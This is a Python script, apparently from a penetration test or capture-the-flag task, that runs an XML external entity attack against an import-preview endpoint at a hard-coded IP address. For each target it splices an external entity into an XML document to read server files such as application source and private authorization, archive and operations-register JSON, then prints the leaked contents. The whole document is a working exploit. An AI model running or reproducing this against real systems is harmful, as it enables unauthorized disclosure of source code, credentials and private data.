import urllib.request, urllib.error, time

B = 'http://89.108.127.99:8097'
doc = open('/tmp/mr/doc.xml', encoding='utf-8').read()
targets = ['file:///app/main.py', 'file:///app/app.py', 'file:///app/server.py',
           'file:///app/private/authorization.json', 'file:///app/private/archive.json',
           'file:///app/private/operations-register.json']
for uri in targets:
    xml = doc.replace('<!ENTITY footer', '<!ENTITY x SYSTEM "' + uri + '"><!ENTITY footer') if '<!ENTITY footer' in doc else None
    if xml is None:
        xml = doc.replace('<m:Narrative>&footer;</m:Narrative>',
                          '<m:Narrative>&x;</m:Narrative>').replace(
                          '<!DOCTYPE m:ClearingEnvelope SYSTEM "file:///app/private/clearing.dtd">',
                          '<!DOCTYPE m:ClearingEnvelope SYSTEM "file:///app/private/clearing.dtd" [<!ENTITY x SYSTEM "' + uri + '">]>')
    r = urllib.request.Request(B + '/api/imports/preview', data=xml.encode(),
                               headers={'Content-Type': 'application/xml'}, method='POST')
    try:
        with urllib.request.urlopen(r, timeout=20) as resp:
            body = resp.read().decode('utf-8', 'replace')
            print(f'== {uri} {resp.status} len={len(body)} ==', flush=True)
            print(body[:3000], flush=True)
    except urllib.error.HTTPError as e:
        print(f'== {uri} {e.code} ==', e.read().decode('utf-8', 'replace')[:200], flush=True)
    time.sleep(2.5)
print('DONE')
